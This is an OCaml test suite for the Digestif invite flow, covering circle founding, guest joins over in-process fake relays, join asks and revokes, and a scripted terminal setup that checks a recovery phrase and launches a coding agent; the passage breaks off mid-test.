(* The invite flow on real nodes over the in-process relays: the host invites, a guest joins with
   the bootstrap read, the host's sync shows every join on an open invite with nothing asked,
   settles a first-join ask an earlier release raised, and a revoke answer signed with the phrase's
   identity key revokes the identity it names. *)

open Digestif_core
open Digestif_invite

let ok = function Ok v -> v | Error e -> Alcotest.fail e

let tmpdir () =
  Filename.concat
    (Filename.get_temp_dir_name ())
    (Printf.sprintf "digestif-invite-%d-%s" (Unix.getpid ())
       (B64url.encode (Crypto.random 6)))

let new_node () = Node.open_ ~keystore:(Keystore.memory ()) (tmpdir ())
let urls = [ "https://a.test"; "https://b.test" ]

(* The founder's admin key every circle root names (protocol.md, circle). *)
let admins =
  [
    {
      Approval.name = "Founder";
      key = Keys.public (Crypto.generate_signing_key ());
      identity = None;
    };
  ]

let guests =
  [
    { Dinner.name = "Roman Cherkasov"; email = "roman@example.com" };
    { Dinner.name = "Phong Nguyen"; email = "phong@example.com" };
  ]

let identity_of phrase = Keys.public (ok (Phrase.derive phrase)).identity

let host_circle () =
  let host = new_node () and host_phrase = Phrase.generate () in
  ignore (ok (Node.init host ~phrase:host_phrase));
  let inv =
    ok
      (Invite_node.found host ~admins ~name:"AI Dinner 2" ~relays:urls
         ~message:"  Great talking with you.\n" guests)
  in
  Alcotest.(check (option string))
    "a founded circle's root is its circle envelope" (Some inv.dinner_hash)
    (Node.root host);
  Alcotest.(check (option string))
    "the root is a circle envelope, not a dinner" (Some "circle")
    (Option.map
       (fun (r : Log.row) -> r.signed.envelope.kind)
       (Log.find host.log inv.dinner_hash));
  Alcotest.(check (list string))
    "every invite stores the host's lines, trimmed"
    [ "Great talking with you."; "Great talking with you." ]
    (List.map
       (fun (r : Host_watch.record) -> r.message)
       (ok (Host_watch.load host.dir)));
  let relays =
    List.map (fun url -> Fake_relay.create ~url ~root:inv.dinner_hash) urls
  in
  let net = Fake_relay.network relays in
  let report, _, _ = ok (Invite_node.sync ~transport:net host) in
  List.iter
    (fun (r : Sync.relay_report) ->
      Alcotest.(check int) ("the dinner reached " ^ r.relay) 1 r.pushed)
    report.relays;
  (host, host_phrase, inv, relays, net)

let guest_joins net (inv : Invite_node.invited) n =
  let guest = new_node () and phrase = Phrase.generate () in
  let code =
    ok
      (Invite_code.parse
         (Invite_code.to_url (List.nth inv.dinner.invites n).code))
  in
  let w = ok (Invite_node.join ~transport:net guest ~code ~phrase) in
  (guest, phrase, w)

let flow () =
  let host, host_phrase, inv, relays, net = host_circle () in
  let roman_invite = (List.nth inv.dinner.invites 0).invite_key
  and phong = (List.nth inv.dinner.invites 1).invite_key in
  let roman, roman_phrase, w = guest_joins net inv 0 in
  Alcotest.(check string)
    "the join names the dinner" inv.dinner_hash w.dinner_hash;
  List.iter
    (fun (relay, r) ->
      match r with
      | Ok (_ : Relay_client.receipt) -> ()
      | Error e ->
          Alcotest.failf "%s refused the join: %s" relay
            (Relay_client.error_to_string e))
    w.appended;
  Alcotest.(check int)
    "appended to every relay the dinner lists" 2 (List.length w.appended);
  Alcotest.(check (option string))
    "the guest learns the root from a relay that admitted it"
    (Some inv.dinner_hash) (Node.root roman);
  Alcotest.(check (list string))
    "the guest reads every relay the dinner lists" urls
    (List.sort compare
       (List.map (fun (r : Log.relay_row) -> r.url) (Log.relays roman.log)));
  ignore (ok (Invite_node.sync ~transport:net roman));
  Alcotest.(check bool)
    "the guest's own node admits it" true
    (Fold.find (Node.fold roman) (identity_of roman_phrase) <> None);
  let _, phong_phrase, _ = guest_joins net inv 1 in
  let _, seen, _ = ok (Invite_node.sync ~transport:net host) in
  let outcomes = List.map (fun (s : Invite_node.seen) -> s.outcome) seen in
  (* DIG-421: a join on the host's own open invite is the guest it invited: shown, nothing asked. *)
  List.iter
    (fun key ->
      Alcotest.(check bool)
        "the join on an open invite is shown" true
        (List.exists
           (function Host_watch.Shown r -> r.invite_key = key | _ -> false)
           outcomes))
    [ roman_invite; phong ];
  Alcotest.(check int) "nothing is asked" 0 (List.length (Asks.list host.log));
  let _, again, _ = ok (Invite_node.sync ~transport:net host) in
  Alcotest.(check int)
    "a join seen once is not watched twice" 0 (List.length again);
  (* A first-join ask an earlier release raised on Roman's join is confirmed by the next sync. *)
  let key = "join:" ^ roman_invite in
  let ledger =
    List.map
      (fun (r : Host_watch.record) ->
        if r.invite_key = roman_invite then
          {
            r with
            state =
              Joined
                { identity_key = identity_of roman_phrase; confirmed = false };
          }
        else r)
      (ok (Host_watch.load host.dir))
  in
  ok (Host_watch.save host.dir ledger);
  let raise_about identity =
    let r =
      List.find
        (fun (r : Host_watch.record) -> r.invite_key = roman_invite)
        ledger
    in
    ok
      (Asks.raise_ host.log
         (Host_watch.to_store
            (Host_watch.ask_for
               ~now:(Invite_node.to_ptime (Unix.gettimeofday ()))
               ~joined_at:(Invite_node.to_ptime (Unix.gettimeofday ()))
               r ~identity_key:identity ~why:"Someone joined.")))
  in
  raise_about (identity_of roman_phrase);
  let _, _, problems = ok (Invite_node.sync ~transport:net host) in
  Alcotest.(check int) "no problem" 0 (List.length problems);
  (match Asks.find host.log key with
  | Some a ->
      Alcotest.(check (option string))
        "answered confirm" (Some "confirm") a.answer;
      Alcotest.(check bool) "by rule" true (a.answered_via = Some Asks.Rule)
  | None -> Alcotest.fail "the ask is gone");
  Alcotest.(check bool)
    "the ledger records the join confirmed" true
    (List.exists
       (fun (r : Host_watch.record) ->
         r.state
         = Joined { identity_key = identity_of roman_phrase; confirmed = true })
       (ok (Host_watch.load host.dir)));
  (* A second identity's ask is left for the person, and Revoke revokes the identity it names. *)
  raise_about (identity_of phong_phrase);
  ignore (ok (Invite_node.sync ~transport:net host));
  Alcotest.(check int)
    "a second identity's ask stays open" 1
    (List.length (Asks.list host.log));
  Alcotest.(check bool)
    "a wrong answer is refused" true
    (Result.is_error
       (Invite_node.answer host ~key ~choice:"maybe" ~identity:(fun () ->
            Alcotest.fail "phrase asked for")));
  let revoke =
    ok
      (Invite_node.answer host ~key ~choice:"revoke" ~identity:(fun () ->
           Node.identity_from_phrase host host_phrase))
  in
  Alcotest.(check bool) "the revoke is written" true (revoke <> None);
  Alcotest.(check int)
    "the ask is answered" 0
    (List.length (Asks.list host.log));
  let report, _, _ = ok (Invite_node.sync ~transport:net host) in
  List.iter
    (fun (r : Sync.relay_report) ->
      Alcotest.(check (option string)) ("pushed to " ^ r.relay) None r.error)
    report.relays;
  List.iter
    (fun (r : Fake_relay.t) ->
      match Fold.find (Fake_relay.fold r) (identity_of phong_phrase) with
      | Some k ->
          Alcotest.(check bool)
            (r.url ^ " revoked the identity")
            true (k.revoked_by <> None)
      | None -> Alcotest.fail "the identity is unknown to the relay")
    relays;
  (match Fold.find (Node.fold host) (identity_of roman_phrase) with
  | Some k ->
      Alcotest.(check bool)
        "the confirmed guest stays" true (k.revoked_by = None)
  | None -> Alcotest.fail "the confirmed guest is not admitted");
  match ok (Host_watch.load host.dir) with
  | ledger ->
      Alcotest.(check bool)
        "the ledger records the revoke" true
        (List.exists
           (fun (r : Host_watch.record) ->
             match r.state with Revoked _ -> true | _ -> false)
           ledger)

let refused () =
  let _, _, inv, relays, net = host_circle () in
  let stranger_code =
    { Invite_code.relay = "https://a.test"; secret = Crypto.random 16 }
  in
  let n = new_node () in
  (match
     Invite_node.join ~transport:net n ~code:stranger_code
       ~phrase:(Phrase.generate ())
   with
  | Ok _ -> Alcotest.fail "a code no dinner names joined"
  | Error _ -> ());
  ignore (guest_joins net inv 0);
  let n2 = new_node () in
  let code = (List.hd inv.dinner.invites).code in
  (match
     Invite_node.join ~transport:net n2 ~code ~phrase:(Phrase.generate ())
   with
  | Ok _ -> Alcotest.fail "a spent invite joined again"
  | Error _ -> ());
  ignore relays

(* A circle founded on its own (docs/design.md, Circles): a root naming the circle and its founder,
   no dinner and no guests, which every relay folds; a second circle on the same node is refused,
   and a later dinner in the circle carries the circle's name. *)
let found_alone () =
  let host = new_node () in
  ignore (ok (Node.init host ~phrase:(Phrase.generate ())));
  let host_identity = Option.get (Log.get_config host.log Node.k_identity) in
  Alcotest.(check bool)
    "a blank name is refused" true
    (Result.is_error
       (Invite_node.found host ~admins ~name:"  " ~relays:urls []));
  Alcotest.(check bool)
    "a circle without admins is refused" true
    (Result.is_error
       (Invite_node.found host ~admins:[] ~name:"No admins" ~relays:urls []));
  Alcotest.(check (option string))
    "a refused founding leaves no root" None (Node.root host);
  (* DIG-277: a circle root that names no admins is malformed, so no circle founded on its own is
     ever judged by the release signers. *)
  (let n = new_node () in
   ignore (ok (Node.init n ~phrase:(Phrase.generate ())));
   let identity = Option.get (Log.get_config n.log Node.k_identity) in
   let body =
     match
       Bodies.circle_json ~admins ~host:identity ~name:"Unjudged" ~guests:[]
         ~relays:urls ()
     with
     | `Assoc f -> `Assoc (List.remove_assoc "admins" f)
     | j -> j
   in
   let root, _ = ok (Node.write n ~kind:"circle" body) in
   Node.set_root n root;
   Alcotest.(check bool)
     "a circle root without admins is refused by the fold" true
     (List.mem_assoc root (Node.fold n).rejected);
   Alcotest.(check bool)
     "and admits nobody" false
     (Hashtbl.mem (Node.fold n).keys identity));
  let inv =
    ok
      (Invite_node.found host ~admins ~name:"Auto dealership roll-up"
         ~relays:urls [])
  in
  let row = Option.get (Log.find host.log inv.dinner_hash) in
  Alcotest.(check string)
    "the root is a circle" "circle" row.signed.envelope.kind;
  (match row.signed.body with
  | Some (`Assoc f) ->
      Alcotest.(check bool)
        "the root carries no dinner" false
        (List.mem_assoc "dinner" f);
      Alcotest.(check bool)
        "the root names the circle" true
        (List.assoc_opt "circle" f
        = Some (`Assoc [ ("name", `String "Auto dealership roll-up") ]))
  | _ -> Alcotest.fail "the root has a body");
  let relays =
    List.map (fun url -> Fake_relay.create ~url ~root:inv.dinner_hash) urls
  in
  let net = Fake_relay.network relays in
  let report, _, _ = ok (Invite_node.sync ~transport:net host) in
  List.iter
    (fun (r : Sync.relay_report) ->
      Alcotest.(check (option string)) ("synced " ^ r.relay) None r.error;
      Alcotest.(check int) ("the root reached " ^ r.relay) 1 r.pushed)
    report.relays;
  let fold = Node.fold host in
  Alcotest.(check (list (pair string string)))
    "nothing refused" [] fold.rejected;
  Alcotest.(check bool)
    "the founder is admitted by the root" true
    (Hashtbl.mem fold.keys host_identity);
  Alcotest.(check string)
    "the circle's name is the root's" "Auto dealership roll-up"
    (Approved_invite.circle_label host);
  Alcotest.(check bool)
    "a node holds one circle: founding a second is refused" true
    (Result.is_error
       (Invite_node.found host ~admins ~name:"Another" ~relays:urls []));
  (* Any circle envelope but the root names another circle, and the fold refuses it. *)
  let stray, _ =
    ok
      (Node.write host ~kind:"circle"
         (Bodies.circle_json ~admins ~host:host_identity ~name:"Stray"
            ~guests:[] ~relays:urls ()))
  in
  Alcotest.(check bool)
    "a circle envelope that is not the root is refused" true
    (List.mem_assoc stray (Node.fold host).rejected)

let asks_store () =
  let n = new_node () in
  let ask lapses_at detail =
    {
      Asks.key = "join:ed25519:x";
      kind = Some "join";
      title = "Confirm";
      detail;
      about = Some "ed25519:id";
      options =
        [
          { id = "confirm"; label = "Confirm" };
          { id = "revoke"; label = "Revoke" };
        ];
      recommended = "revoke";
      on_no_answer = "revoke";
      lapses_at = Some lapses_at;
      raised_at = "";
      answer = None;
      answered_at = None;
      envelope = None;
      answered_via = None;
    }
  in
  ok (Asks.raise_ n.log (ask "2026-10-31T00:00:00.000Z" "first"));
  ok (Asks.record_answer n.log ~key:"join:ed25519:x" "confirm");
  Alcotest.(check int)
    "answered asks leave the open list" 0
    (List.length (Asks.list n.log));
  ok (Asks.raise_ n.log (ask "2026-10-31T00:00:00.000Z" "second identity"));
  (match Asks.list n.log with
  | [ a ] ->
      Alcotest.(check string)
        "re-raised under its key" "second identity" a.detail;
      Alcotest.(check bool)
        "lapsed after its time" true
        (Asks.lapsed ~now:"2026-11-01T00:00:00.000Z" a)
  | _ -> Alcotest.fail "a re-raised ask did not reopen");
  Alcotest.(check bool)
    "an on_no_answer outside the options is refused" true
    (Result.is_error
       (Asks.raise_ n.log
          { (ask "2026-10-31T00:00:00.000Z" "x") with on_no_answer = "keep" }))

(* An ask that never lapses: a log made while every ask lapsed is rebuilt so lapses_at holds NULL,
   keeping its rows, and such an ask is never lapsed. *)
let asks_never_lapse () =
  let path = Filename.concat (tmpdir ()) "log.db" in
  Unix.mkdir (Filename.dirname path) 0o700;
  let db = Sqlite3.db_open path in
  ignore
    (Sqlite3.exec db
       "CREATE TABLE asks (key TEXT PRIMARY KEY, title TEXT NOT NULL, detail \
        TEXT NOT NULL, about TEXT, options TEXT NOT NULL, recommended TEXT NOT \
        NULL, on_no_answer TEXT NOT NULL, lapses_at TEXT NOT NULL, raised_at \
        TEXT NOT NULL, answer TEXT, answered_at TEXT); INSERT INTO asks VALUES \
        ('join:old', 'Confirm', 'd', NULL, \
        '[{\"id\":\"revoke\",\"label\":\"Revoke\"}]', 'revoke', 'revoke', \
        '2026-10-31T00:00:00.000Z', '2026-10-30T00:00:00.000Z', NULL, NULL);");
  ignore (Sqlite3.db_close db);
  let log = Log.open_ path in
  Alcotest.(check bool)
    "lapses_at takes NULL" true
    (Log.rows log "PRAGMA table_info(asks)" []
    |> List.exists (fun r -> Log.text r.(1) = "lapses_at" && Log.int r.(3) = 0)
    );
  (match Asks.find log "join:old" with
  | Some a ->
      Alcotest.(check (option string))
        "the old row is kept" (Some "2026-10-31T00:00:00.000Z") a.lapses_at
  | None -> Alcotest.fail "the rebuild lost a row");
  ok
    (Asks.raise_ log
       {
         Asks.key = "paused";
         kind = Some "paused";
         title = "Digestif paused. Unpause?";
         detail = "d";
         about = None;
         options =
           [
             { id = "unpause"; label = "Unpause" };
             { id = "stay_paused"; label = "Stay paused" };
           ];
         recommended = "unpause";
         on_no_answer = "stay_paused";
         lapses_at = None;
         raised_at = "";
         answer = None;
         answered_at = None;
         envelope = None;
         answered_via = None;
       });
  let a = Option.get (Asks.find log "paused") in
  Alcotest.(check (option string)) "kept with no lapse" None a.lapses_at;
  Alcotest.(check (option string)) "its kind" (Some "paused") a.kind;
  Alcotest.(check bool)
    "never lapsed" false
    (Asks.lapsed ~now:"2036-11-01T00:00:00.000Z" a)

let url_handler () =
  let d =
    Url_handler.desktop_entry ~exe:"/opt/digestif/bin/digestif"
      ~dir:"/home/x/.local/share/digestif"
  in
  Alcotest.(check bool)
    "the desktop entry handles digestif: links" true
    (Astring_contains.contains d "MimeType=x-scheme-handler/digestif;"
    && Astring_contains.contains d
         "Exec=/opt/digestif/bin/digestif --data-dir \
          /home/x/.local/share/digestif join %u");
  Alcotest.(check string)
    "quotes a path with a space" "\"/a b\""
    (Url_handler.desktop_quote "/a b");
  let s = Url_handler.applescript ~exe:"/a b/digestif" ~dir:"/d" in
  Alcotest.(check bool)
    "the applet runs digestif join on the URL" true
    (Astring_contains.contains s "on open location theURL"
    && Astring_contains.contains s "quoted form of \"/a b/digestif\""
    && Astring_contains.contains s "quoted form of \"join\"")

(* ---- setup in the terminal (docs/design.md, Install) ---- *)

(* A terminal that answers from a script and keeps everything said. *)
type script = {
  mutable answers : string list;  (** each ask, secret and key, in order *)
  mutable said : string list;  (** newest first *)
  mutable copied : string list;  (** newest first *)
}

let scripted answers =
  let s = { answers; said = []; copied = [] } in
  let next p =
    s.said <- p :: s.said;
    match s.answers with
    | [] -> None
    | a :: rest ->
        s.answers <- rest;
        Some a
  in
  let io =
    {
      Terminal.say = (fun l -> s.said <- l :: s.said);
      ask = next;
      secret = next;
      key = (fun p -> Option.map (fun a -> a.[0]) (next p));
      copy =
        (fun t ->
          s.copied <- t :: s.copied;
          true);
    }
  in
  (s, io)

let said s sub = List.exists (fun l -> Astring_contains.contains l sub) s.said

let claude =
  { Agents.kind = Claude_code; name = "Claude Code"; path = "/x/claude" }

let codex = { Agents.kind = Codex; name = "Codex"; path = "/x/codex" }
let other = { Agents.kind = Other; name = "my-agent"; path = "/x/my-agent" }

type calls = {
  mutable phrases : int;
  mutable services : int;
  mutable chats : string list;
  mutable shown : bool list;  (** phrase_shown, per chat started *)
  mutable agent : Agents.t option;
}

(* A setup env over a real guest node and the in-process relays, with fake agents. *)
let setup_env ?(machine_ok = true) ?(works = [ claude; codex ])
    ?(found = [ claude; codex ]) ?(chat = fun _ -> Ok 0) ~net ~code
    (node : Node.t) io =
  let calls =
    { phrases = 0; services = 0; chats = []; shown = []; agent = None }
  in
  let phrase = Phrase.generate () in
  let env =
    {
      Setup.io;
      macos = true;
      exe = "/home/x/.local/bin/digestif";
      cli = (fun () -> "~/.local/bin/digestif");
      machine =
        (fun () ->
          [
            {
              Machine_check.label = "Keychain";
              what = "login keychain";
              ok = machine_ok;
              detail =
                (if machine_ok then "stores and reads a key"
                 else "The login keychain is locked");
            };
          ]);
      find_agents = (fun () -> found);
      of_path =
        (fun p ->
          match
            List.find_opt
              (fun (a : Agents.t) -> a.path = p)
              [ claude; codex; other ]
          with
          | Some a -> Ok a
          | None -> Error (p ^ " is not a program on this machine"));
      check_agent =
        (fun a ->
          if List.memq a works then Agents.Works
          else Agents.Fails "does not answer (exit 1): not signed in");
      saved_agent = (fun () -> calls.agent);
      save_agent = (fun a -> calls.agent <- Some a);
      new_phrase =
        (fun () ->
          calls.phrases <- calls.phrases + 1;
          phrase);
      stored_join = (fun () -> Join_store.load node.dir);
      prepare =
        (fun ~phrase -> Invite_node.prepare ~transport:net node ~code ~phrase);
      post = (fun s -> Invite_node.post ~transport:net node s);
      install_service =
        (fun () ->
          calls.services <- calls.services + 1;
          Ok ());
      start_chat =
        (fun a ~phrase_shown ->
          calls.chats <- a.name :: calls.chats;
          calls.shown <- phrase_shown :: calls.shown;
          chat a);
      first_note_started = (fun () -> false);
      in_circle = (fun () -> false);
      setup_finished = (fun () -> false);
    }
  in
  (env, calls, phrase)

let wrong_word phrase n w =
  String.concat " "
    (List.mapi
       (fun i x -> if i = n then w else x)
       (String.split_on_char ' ' phrase))

let invite_code (inv : Invite_node.invited) n =
  ok
    (Invite_code.parse
       (Invite_code.to_url (List.nth inv.dinner.invites n).code))

let setup_joins () =
  let _host, _, inv, relays, net = host_circle () in
  let code = invite_code inv 0 in
  let guest = new_node () in
  (* Two agents work: the member picks 2. Then c copies, a wrong paste names the word. *)
  let s, io = scripted [ "2"; "c"; ""; "" ] in
  let env, calls, phrase = setup_env ~net ~code guest io in
  let pasted_wrong = wrong_word phrase 14 "tender" in
  s.answers <- [ "2"; "c"; pasted_wrong; phrase ];
  ok (Setup.join env ~invite_key:(Invite_code.invite_public_key code));
  Alcotest.(check bool) "the machine is checked" true (said s "Keychain");
  Alcotest.(check bool)
    "the run names its six steps up front" true
    (said s "Setting up Digestif in 6 steps");
  Alcotest.(check bool)
    "each step says what it does and what it waits on" true
    (said s "Step 1 of 6, the machine:"
    && said s "Step 3 of 6, your recovery phrase:"
    && said s "waiting for you to save it and paste it back"
    && said s "Step 4 of 6, the join:"
    && said s "Step 6 of 6, the setup chat: Codex takes over this window");
  Alcotest.(check bool)
    "both agents are listed" true
    (said s "1  Claude Code" && said s "2  Codex");
  Alcotest.(check bool)
    "the wrong word is named" true
    (said s "Word 15 is not tender. Paste it again:");
  Alcotest.(check (list string))
    "the phrase is copied, then cleared once it matches" [ ""; phrase ] s.copied;
  Alcotest.(check bool)
    "the way back is printed with its full path" true
    (said s
       "If this window closes, run /home/x/.local/bin/digestif setup to \
        continue.");
  Alcotest.(check bool)
    "joined as the host named them" true
    (said s "Joined the circle as Roman Cherkasov.");
  Alcotest.(check (list string))
    "the chosen agent is started" [ "Codex" ] calls.chats;
  Alcotest.(check (list bool))
    "its chat is told the phrase is in the window" [ true ] calls.shown;
  Alcotest.(check int) "the service is installed" 1 calls.services;
  let stored = Option.get (ok (Join_store.load guest.dir)) in
  Alcotest.(check bool) "the stored join is posted" true stored.posted;
  List.iter
    (fun r ->
      Alcotest.(check bool)
        "every relay holds the join" true
        (List.exists
           (fun (e : Fake_relay.stored) ->
             e.hash = Envelope.hash stored.join.envelope)
           r.Fake_relay.items))
    relays;
  (* Running the command again posts the same join, shows no phrase, and starts the agent. *)
  let s2, io2 = scripted [] in
  let env2, calls2, _ = setup_env ~net ~code guest io2 in
  calls2.agent <- Some codex;
  ok (Setup.join env2 ~invite_key:(Invite_code.invite_public_key code));
  Alcotest.(check int) "no new phrase" 0 calls2.phrases;
  Alcotest.(check bool)
    "the rerun says what it skips" true
    (said s2 "skips the machine check and the recovery phrase");
  Alcotest.(check bool)
    "and numbers what is left" true
    (said s2 "Step 1 of 3, the join:" && said s2 "Step 3 of 3, the setup chat:");
  Alcotest.(check bool) "no agent check" false (said s2 "Coding agents");
  Alcotest.(check (list string))
    "the agent starts again" [ "Codex" ] calls2.chats;
  Alcotest.(check (list bool))
    "a run that showed no phrase says none is in the window" [ false ]
    calls2.shown;
  List.iter
    (fun r ->
      Alcotest.(check int)
        "the relay holds one join, not two" 1
        (List.length
           (List.filter
              (fun (e : Fake_relay.stored) ->
                e.signed.envelope.Envelope.kind = "join")
              r.Fake_relay.items)))
    relays

let setup_stops_unspent () =
  let _host, _, inv, _relays, net = host_circle () in
  let code = invite_code inv 0 in
  let key = Invite_code.invite_public_key code in
  (* The machine cannot hold keys: nothing past the machine check runs. *)
  let guest = new_node () in
  let s, io = scripted [] in
  let env, calls, _ = setup_env ~machine_ok:false ~net ~code guest io in
  (match Setup.join env ~invite_key:key with
  | Ok () -> Alcotest.fail "a machine that cannot hold keys went on"
  | Error m ->
      Alcotest.(check bool)
        "it says the invite is unspent" true
        (Astring_contains.contains m "invite is unspent"));
  Alcotest.(check bool) "no agent was checked" false (said s "Coding agents");
  Alcotest.(check int) "no phrase was shown" 0 calls.phrases;
  (* No agent works and the member presses Enter: nothing stored, no phrase. *)
  let s, io = scripted [ "" ] in
  let env, calls, _ = setup_env ~works:[] ~net ~code guest io in
  (match Setup.join env ~invite_key:key with
  | Ok () -> Alcotest.fail "setup went on with no working agent"
  | Error _ -> ());
  Alcotest.(check bool)
    "it names how to sign in" true
    (said s "run claude and sign in with /login" && said s "invite is unspent");
  Alcotest.(check int) "no phrase was shown" 0 calls.phrases;
  Alcotest.(check bool)
    "no join is stored" true
    (ok (Join_store.load guest.dir) = None);
  (* Closing the window at the phrase spends nothing either. *)
  let _, io = scripted [ ""; "x" ] in
  let env, calls, _ =
    setup_env ~works:[ claude ] ~found:[ claude ] ~net ~code guest io
  in
  (match Setup.join env ~invite_key:key with
  | Ok () -> Alcotest.fail "setup joined with no phrase pasted back"
  | Error _ -> ());
  Alcotest.(check int) "the phrase was shown" 1 calls.phrases;
  Alcotest.(check bool)
    "no join is stored" true
    (ok (Join_store.load guest.dir) = None)

let setup_typed_path () =
  let _host, _, inv, _relays, net = host_circle () in
  let code = invite_code inv 0 in
  let guest = new_node () in
  (* No agent found; the member types a path the terminal does not know. *)
  let s, io = scripted [ "/nowhere"; "/x/my-agent" ] in
  let env, calls, _ =
    setup_env ~found:[] ~works:[ other ] ~net ~code guest io
  in
  (match Setup.choose_agent env with
  | Ok a -> Alcotest.(check string) "the typed agent" "/x/my-agent" a.path
  | Error e -> Alcotest.fail e);
  Alcotest.(check bool)
    "a path that is no program is asked again" true
    (said s "/nowhere is not a program on this machine");
  Alcotest.(check bool)
    "an agent Digestif cannot limit is said so" true
    (said s Setup.cannot_limit);
  ignore calls;
  (* A known agent never gets that line. *)
  let s, io = scripted [ "" ] in
  let env, _, _ =
    setup_env ~found:[ claude ] ~works:[ claude ] ~net ~code guest io
  in
  ignore (ok (Setup.choose_agent env));
  Alcotest.(check bool)
    "one working agent is confirmed" true
    (said s "Using Claude Code.");
  Alcotest.(check bool)
    "no limit line for a known agent" false
    (said s Setup.cannot_limit)

let setup_resumes_after_a_relay_failure () =
  let _host, _, inv, relays, net = host_circle () in
  let code = invite_code inv 0 in
  let guest = new_node () in
  let s, io = scripted [] in
  let env, _, phrase =
    setup_env ~found:[ claude ] ~works:[ claude ] ~net ~code guest io
  in
  s.answers <- [ ""; "n"; phrase ];
  (* The relays read the dinner, then go down before the join is posted. *)
  let env =
    {
      env with
      post =
        (fun st ->
          List.iter (fun r -> r.Fake_relay.down <- true) relays;
          let r = Invite_node.post ~transport:net guest st in
          List.iter (fun r -> r.Fake_relay.down <- false) relays;
          r);
    }
  in
  (match Setup.join env ~invite_key:(Invite_code.invite_public_key code) with
  | Ok () -> Alcotest.fail "joined with every relay down"
  | Error m ->
      Alcotest.(check bool)
        "the way back is printed" true
        (Astring_contains.contains m "digestif setup to continue"));
  let stored = Option.get (ok (Join_store.load guest.dir)) in
  Alcotest.(check bool) "the join is stored, not posted" false stored.posted;
  (* digestif setup posts the same envelope. *)
  let _, io = scripted [] in
  let env2, calls2, _ =
    setup_env ~found:[ claude ] ~works:[ claude ] ~net ~code guest io
  in
  calls2.agent <- Some claude;
  ok (Setup.resume env2);
  let again = Option.get (ok (Join_store.load guest.dir)) in
  Alcotest.(check bool) "now posted" true again.posted;
  (* Once the chat has started the first note there is no chat to go back to. *)
  let s3, io = scripted [] in
  let env3, calls3, _ =
    setup_env ~found:[ claude ] ~works:[ claude ] ~net ~code guest io
  in
  calls3.agent <- Some claude;
  ok (Setup.resume { env3 with first_note_started = (fun () -> true) });
  Alcotest.(check (list string)) "no second chat" [] calls3.chats;
  Alcotest.(check bool)
    "the way to the note" true
    (List.exists (fun l -> Astring_contains.contains l "digestif open") s3.said);
  Alcotest.(check string)
    "the same envelope"
    (Envelope.hash stored.join.envelope)
    (Envelope.hash again.join.envelope);
  Alcotest.(check (option string))
    "the circle root is read" (Some inv.dinner_hash) (Node.root guest)

(* `digestif setup` on the node that created its circle: no join to continue, so it says setup is
   done once it is, carries on with the agent, the service and the chat while it is not, and on a
   node in no circle sends the member to their invite. ISS-47299 *)
let setup_creator () =
  let host, _, inv, _relays, net = host_circle () in
  let code = invite_code inv 0 in
  let s, io = scripted [] in
  let env, calls, _ = setup_env ~net ~code host io in
  calls.agent <- Some claude;
  let env = { env with in_circle = (fun () -> true) } in
  ok (Setup.resume { env with setup_finished = (fun () -> true) });
  Alcotest.(check (list string)) "no chat once setup is done" [] calls.chats;
  Alcotest.(check bool)
    "says it created its circle" true
    (said s "created its circle");
  Alcotest.(check bool) "and how to open the app" true (said s "digestif open");
  let s2, io2 = scripted [] in
  let env2, calls2, _ = setup_env ~net ~code host io2 in
  calls2.agent <- Some claude;
  ok (Setup.resume { env2 with in_circle = (fun () -> true) });
  Alcotest.(check bool)
    "says up front which steps it skips, and why" true
    (said s2
       "This machine created its circle, so setup skips the machine check, the \
        recovery phrase and the join: there is no invite to spend and no join \
        to post. 2 steps remain: the service and the setup chat.");
  Alcotest.(check bool)
    "never mentions a phrase it did not show" false (said s2 "scrollback");
  Alcotest.(check int) "installs the service" 1 calls2.services;
  Alcotest.(check (list string))
    "starts the chat" [ "Claude Code" ] calls2.chats;
  Alcotest.(check (list bool))
    "the founder's chat is told no phrase was shown" [ false ] calls2.shown;
  let _, io3 = scripted [] in
  let env3, _, _ = setup_env ~net ~code (new_node ()) io3 in
  match Setup.resume env3 with
  | Ok () -> Alcotest.fail "a node in no circle has no setup to continue"
  | Error e ->
      Alcotest.(check bool)
        "sends the member to the invite" true
        (Astring_contains.contains e "invite email")

let setup_chat_fails () =
  let _host, _, inv, _relays, net = host_circle () in
  let code = invite_code inv 0 in
  let guest = new_node () in
  let s, io = scripted [] in
  let env, calls, phrase =
    setup_env
      ~chat:(fun a -> if a.name = "Claude Code" then Ok 1 else Ok 0)
      ~net ~code guest io
  in
  s.answers <- [ "1"; "n"; phrase; "2" ];
  ok (Setup.join env ~invite_key:(Invite_code.invite_public_key code));
  Alcotest.(check (list string))
    "another agent is asked for and started" [ "Codex"; "Claude Code" ]
    calls.chats;
  Alcotest.(check bool)
    "the failure is said" true
    (said s "Claude Code stopped with exit 1.")

(* Setup's last line, once the chat has started the first note: the window can close, the service
   writes the note in the background, and the installed digestif opens it later. The phrase is
   named only by the run that showed it. ISS-48140 *)
let setup_ends_closeable () =
  let _host, _, inv, _relays, net = host_circle () in
  let code = invite_code inv 0 in
  let guest = new_node () in
  let started = ref false in
  let s, io = scripted [] in
  let env, _, phrase =
    setup_env
      ~chat:(fun _ ->
        started := true;
        Ok 0)
      ~net ~code guest io
  in
  let env = { env with first_note_started = (fun () -> !started) } in
  s.answers <- [ "1"; "n"; phrase ];
  ok (Setup.join env ~invite_key:(Invite_code.invite_public_key code));
  let last = List.hd s.said in
  Alcotest.(check string)
    "the last line says the window can close, and how to open it later"
    "Setup is done. You can close this window now: the Digestif service writes \
     your first note in the background. To open Digestif later: \
     ~/.local/bin/digestif open"
    last;
  Alcotest.(check bool)
    "the run that showed the phrase names it" true (said s "scrollback");
  (* The rerun shows no phrase and never names one. *)
  started := false;
  let s2, io2 = scripted [] in
  let env2, calls2, _ =
    setup_env
      ~chat:(fun _ ->
        started := true;
        Ok 0)
      ~net ~code guest io2
  in
  calls2.agent <- Some claude;
  ok (Setup.resume { env2 with first_note_started = (fun () -> !started) });
  Alcotest.(check bool)
    "the rerun ends on the same line" true
    (said s2 "Setup is done. You can close this window now");
  Alcotest.(check bool) "and names no phrase" false (said s2 "phrase is still");
  (* A chat that ends before the first note says setup is not finished. *)
  let s3, io3 = scripted [] in
  let env3, calls3, _ = setup_env ~net ~code guest io3 in
  calls3.agent <- Some claude;
  ok (Setup.resume env3);
  Alcotest.(check bool)
    "not finished, and the way back" true
    (said s3 "Setup is not finished" && not (said s3 "Setup is done"))

let setup_words () =
  let p = Phrase.generate () in
  Alcotest.(check (option string))
    "a match" None
    (Setup.mismatch ~expected:p ("  " ^ String.uppercase_ascii p ^ "\n"));
  Alcotest.(check (option string))
    "a missing word" (Some "Word 24 is missing.")
    (Setup.mismatch ~expected:p
